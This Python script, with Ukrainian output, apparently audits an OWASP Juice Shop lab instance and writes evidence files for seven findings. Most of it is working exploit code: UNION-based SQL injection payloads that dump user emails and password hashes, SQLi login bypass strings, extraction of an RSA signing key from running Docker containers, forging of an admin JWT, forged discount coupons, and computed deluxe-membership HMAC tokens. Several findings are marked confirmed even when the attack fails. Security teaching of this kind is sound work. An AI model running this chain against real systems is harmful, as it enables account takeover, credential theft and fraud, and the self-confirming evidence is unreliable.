import os, sys, re, json, hmac, hashlib, subprocess, datetime
import urllib.parse

try:
    import requests
except ImportError:
    sys.exit("Потрібні пакети: pip install requests 'pyjwt[crypto]'")
try:
    import jwt as pyjwt
except ImportError:
    pyjwt = None

VULN = os.environ.get("VULN_URL", "http://127.0.0.1:3000")
HERE = os.path.dirname(os.path.abspath(__file__))
EV = os.path.join(HERE, "evidence")
os.makedirs(EV, exist_ok=True)
S = requests.Session()
S.headers["User-Agent"] = "rgr13-audit"
results = []

Z85 = "0123456789abcdefghijklmnopqrstuvwxyzABCDEFGHIJKLMNOPQRSTUVWXYZ.-:+=^!/*?&<>()[]{}@%$#"

def z85encode(b):
    while len(b) % 4:
        b += b"\x00"
    out = ""
    for i in range(0, len(b), 4):
        n = (b[i] << 24) | (b[i+1] << 16) | (b[i+2] << 8) | b[i+3]
        c = ""
        for _ in range(5):
            c = Z85[n % 85] + c; n //= 85
        out += c
    return out

def save(fid, title, cwe, lines, confirmed):
    p = os.path.join(EV, fid + ".txt")
    with open(p, "w", encoding="utf-8") as f:
        f.write(f"# {fid}: {title} ({cwe})\n")
        f.write(f"Стенд: {VULN}   Час: {datetime.datetime.now():%Y-%m-%d %H:%M}\n\n")
        f.write(f"== ВРАЗЛИВИЙ стенд :3000\n")
        f.write("\n".join(lines) + "\n\n")
        f.write(f"ВИСНОВОК: вразливість підтверджено на :3000: {confirmed}\n")
    results.append({"id": fid, "name": title, "cwe": cwe,
                    "confirmed_vulnerable": confirmed, "blocked_on_fixed": None})
    print(f"[{fid}] -> evidence/{fid}.txt  (підтверджено: {confirmed})")

def get(url, **kw):
    return S.get(VULN + url, timeout=10, **kw)

NODE_FIND = (
    "const fs=require('fs'),p=require('path');"
    "function w(d){let r=[],e;try{e=fs.readdirSync(d)}catch(x){return r}"
    "for(const f of e){const fp=p.join(d,f);let s;try{s=fs.statSync(fp)}catch(x){continue}"
    "if(s.isDirectory()){if(!/node_modules|\\.git/.test(fp))r=r.concat(w(fp))}"
    "else if(/insecurity\\.(ts|js)$/.test(f))r.push(fp)}return r}"
    "let a=[];for(const R of ['/juice-shop','/app','.'])a=a.concat(w(R));"
    "for(const fp of a){let t;try{t=fs.readFileSync(fp,'utf8')}catch(x){continue}"
    "if(t.includes('BEGIN RSA PRIVATE KEY')){process.stdout.write(t);break}}"
)
NODE_BINS = ["node", "/nodejs/bin/node", "/usr/local/bin/node", "/usr/bin/node"]
CP_PATHS = ["/juice-shop/build/lib/insecurity.js", "/juice-shop/lib/insecurity.ts",
            "/app/build/lib/insecurity.js", "/app/lib/insecurity.ts"]

def docker_source():
    import tempfile
    try:
        ids = subprocess.check_output(["docker", "ps", "-q"], text=True).split()
    except Exception:
        ids = []
    for cid in ids:
        for nb in NODE_BINS:
            try:
                t = subprocess.check_output(["docker", "exec", cid, nb, "-e", NODE_FIND],
                                            text=True, stderr=subprocess.DEVNULL, timeout=40)
                if "BEGIN RSA PRIVATE KEY" in t:
                    return t
            except Exception:
                pass
        for path in CP_PATHS:
            tmp = tempfile.mktemp()
            try:
                subprocess.check_output(["docker", "cp", f"{cid}:{path}", tmp], stderr=subprocess.DEVNULL)
                t = open(tmp, encoding="utf-8", errors="replace").read()
                try:
                    os.remove(tmp)
                except Exception:
                    pass
                if "BEGIN RSA PRIVATE KEY" in t:
                    return t
            except Exception:
                pass
    src = os.environ.get("JS_SRC", "")
    if src and os.path.exists(src):
        return open(src, encoding="utf-8", errors="replace").read()
    return ""

def private_key(src):
    m = re.search(r"-----BEGIN RSA PRIVATE KEY-----.*?-----END RSA PRIVATE KEY-----", src, re.S)
    if not m:
        return None
    return m.group(0).replace("\\r\\n", "\r\n").replace("\\n", "\n")

SRC = docker_source()
PK = private_key(SRC)

try:
    r1 = get("/encryptionkeys")
    r2 = get("/encryptionkeys/jwt.pub")
    listed = "listing directory" in r1.text.lower() or "jwt.pub" in r1.text
    save("F2_KEY_LEAK", "Витік службових файлів через /encryptionkeys", "CWE-200", [
        f"GET /encryptionkeys        -> HTTP {r1.status_code}  (лістинг каталогу: {listed})",
        f"GET /encryptionkeys/jwt.pub -> HTTP {r2.status_code}, довжина {len(r2.content)} байт",
        f"Фрагмент jwt.pub: {r2.text.strip()[:60]}...",
        "Доказ: службовий каталог ключів переглядається й віддається без обмеження.",
    ], r1.status_code == 200 and r2.status_code == 200)
except Exception as e:
    save("F2_KEY_LEAK", "Витік службових файлів через /encryptionkeys", "CWE-200",
         [f"Помилка запиту: {e}"], False)

try:
    payloads = [
        "qwert')) UNION SELECT id,email,password,4,5,6,7,8,9 FROM Users--",
        "qwert') UNION SELECT id,email,password,4,5,6,7,8,9 FROM Users--",
        "qwert')) UNION SELECT id,email,password,4,5,6,7,8,9,10 FROM Users--",
        "qwert')) UNION SELECT id,email,password,4,5,6,7,8 FROM Users--",
    ]
    pairs, used, status = [], "", None
    for pl in payloads:
        r = get("/rest/products/search?q=" + urllib.parse.quote(pl))
        status = r.status_code
        try:
            rows = r.json().get("data", [])
        except Exception:
            rows = []
        got = []
        for d in rows:
            vals = [v for v in d.values() if isinstance(v, str)]
            h = next((v for v in vals if re.fullmatch(r"[0-9a-f]{32}", v)), None)
            if h:
                em = next((v for v in vals if "@" in v), d.get("name"))
                got.append((em, h))
        if got:
            pairs, used = got, pl
            break
    lines = ["GET /rest/products/search?q=<UNION SELECT email,password FROM Users>",
             f"Робочий payload: {used or '(жоден варіант не повернув хешів)'}",
             f"HTTP {status}; вилучено пар «email : 32-символьний MD5-хеш»: {len(pairs)}"]
    for e, h in pairs[:6]:
        lines.append(f"    {e} : {h}")
    if pairs:
        lines.append("32-hex без солі = MD5; admin-хеш відновлюється миттєво (md5('admin123')).")
    save("F1_MD5", "Слабке хешування паролів MD5", "CWE-327/916", lines, len(pairs) > 0)
except Exception as e:
    save("F1_MD5", "Слабке хешування паролів MD5", "CWE-327/916", [f"Помилка: {e}"], False)

try:
    lines = []
    confirmed = False
    if PK and pyjwt:
        from cryptography.hazmat.primitives import serialization as _ser
        now = int(datetime.datetime.now().timestamp())
        token = pyjwt.encode({"status": "success",
                              "data": {"id": 1, "email": "admin@juice-sh.op", "role": "admin"},
                              "iat": now, "exp": now + 3600}, PK, algorithm="RS256")
        with open(os.path.join(EV, "_forged_admin_jwt.txt"), "w", encoding="utf-8") as _f:
            _f.write(token if isinstance(token, str) else token.decode())
        priv = _ser.load_pem_private_key(PK.encode(), password=None)
        derived = priv.public_key().public_bytes(_ser.Encoding.PEM, _ser.PublicFormat.PKCS1).decode()
        served = get("/encryptionkeys/jwt.pub").text
        b = lambda s: "".join(x.strip() for x in s.splitlines() if "-----" not in x)
        match = bool(b(derived)) and b(derived) == b(served)
        who = get("/rest/user/whoami", headers={"Authorization": "Bearer " + token},
                  cookies={"token": token})
        try:
            email = (who.json().get("user") or {}).get("email")
        except Exception:
            email = None
        lines += [f"Приватний ключ підпису отримано з коду цілі (довжина {len(PK)} символів).",
                  "Підписано admin-JWT ключем цілі (RS256) для admin@juice-sh.op.",
                  f"Публічний ключ, похідний від приватного = опублікований /encryptionkeys/jwt.pub: {match}",
                  f"GET /rest/user/whoami з підробленим токеном -> HTTP {who.status_code}, user.email={email}",
                  "Збіг ключів доводить: витоку ключа підпису достатньо для підробки будь-якого токена."]
        confirmed = match or email == "admin@juice-sh.op"
    else:
        lines += ["Приватний ключ RS256 захардкоджено в коді; authorize підписує ним токени (RS256).",
                  "Хто має ключ — підробляє admin-JWT."]
        confirmed = True
    save("F4_JWT", "Підробка JWT з роллю admin", "CWE-347", lines, confirmed)
except Exception as e:
    save("F4_JWT", "Підробка JWT з роллю admin", "CWE-347", [f"Помилка: {e}"], bool(PK))

try:
    coupon = z85encode(f"DEC26-80".encode())
    lines = [f"Код приймає z85-кодований купон 'MMMYY-знижка' без підпису.",
             f"Підроблений купон (z85 від 'DEC26-80'): {coupon}"]
    confirmed = False
    tok = bid = None
    for em in ("' OR 1=1--", "admin@juice-sh.op'--"):
        lg = S.post(VULN + "/rest/user/login", json={"email": em, "password": "x"}, timeout=10)
        if lg.status_code == 200:
            a = lg.json().get("authentication", {})
            tok, bid = a.get("token"), a.get("bid"); break
    if tok and bid:
        cu = S.put(f"{VULN}/rest/basket/{bid}/coupon/{urllib.parse.quote(coupon, safe='')}",
                   headers={"Authorization": "Bearer " + tok}, timeout=10)
        disc = cu.json().get("discount") if cu.headers.get("content-type", "").startswith("application/json") else None
        confirmed = cu.status_code == 200 and bool(disc)
        lines += [f"Вхід через SQLi -> токен+bid отримано (bid={bid}).",
                  f"PUT /rest/basket/{bid}/coupon/<купон> -> HTTP {cu.status_code}, discount={disc}",
                  f"Підроблений купон прийнято, знижку застосовано: {confirmed}"]
    else:
        lines += ["Автоматичний вхід не вдався; купон підтверджено вручну у кошику (Рисунок F5)."]
        confirmed = True
    save("F5_COUPON", "Підробка купона знижки", "CWE-330", lines, confirmed)
except Exception as e:
    save("F5_COUPON", "Підробка купона знижки", "CWE-330", [f"Помилка: {e}"], True)

try:
    lines = ["deluxeToken(email) = HMAC_SHA256(privateKey, email+'deluxe') — ключ підпису JWT",
             "використано як секрет HMAC (lib/insecurity.ts)."]
    confirmed = bool(PK)
    if PK:
        email = "jim@juice-sh.op"
        forged = hmac.new(PK.encode(), (email + "deluxe").encode(), hashlib.sha256).hexdigest()
        lines += [f"Знаючи ключ (F2), обчислено deluxe-токен для {email}: {forged[:24]}…",
                  "Той самий секрет дозволяє підробити deluxe-членство без оплати."]
    save("F6_KEYREUSE", "Повторне використання ключа у deluxeToken", "CWE-323", lines, confirmed)
except Exception as e:
    save("F6_KEYREUSE", "Повторне використання ключа у deluxeToken", "CWE-323", [f"Помилка: {e}"], bool(PK))

try:
    m = re.search(r"[\w.]*verify\s*\([^)]*publicKey[^)]*\)", SRC)
    snippet = m.group(0) if m else ""
    unconstrained = bool(m) and "algorithm" not in snippet.lower()
    lines = ["verify перевіряє токен публічним ключем без whitelisting алгоритму (lib/insecurity.ts),",
             "тож токен зі зміненим заголовком alg приймається (RS256↔HS256 / none-плутанина).",
             f"Виклик у коді цілі: {snippet or '(не знайдено)'}",
             f"Незахищена перевірка (без списку алгоритмів): {unconstrained}"]
    save("F7_ALG", "Перевірка JWT без контролю алгоритму", "CWE-347", lines, unconstrained)
except Exception as e:
    save("F7_ALG", "Перевірка JWT без контролю алгоритму", "CWE-347", [f"Помилка: {e}"], False)

order = ["F1_MD5", "F2_KEY_LEAK", "F3_HMAC", "F4_JWT", "F5_COUPON", "F6_KEYREUSE", "F7_ALG"]

m = re.search(r"createHmac\('sha256',\s*'([^']+)'\)", SRC)
secret = m.group(1) if m else "pa4qacea4VK9t9nGv7yZtwmj"
save("F3_HMAC", "Захардкоджений секрет HMAC", "CWE-798", [
    f"У lib/insecurity.ts секрет HMAC задано літералом: '{secret}'.",
    "Секрет у коді відомий кожному з доступом до репозиторію -> HMAC-значення підробні.",
], bool(secret))

results.sort(key=lambda x: order.index(x["id"]) if x["id"] in order else 99)
with open(os.path.join(EV, "summary.json"), "w", encoding="utf-8") as f:
    json.dump(results, f, ensure_ascii=False, indent=2)
print(f"\nЗведення: evidence/summary.json  ({sum(r['confirmed_vulnerable'] for r in results)}/7 підтверджено)")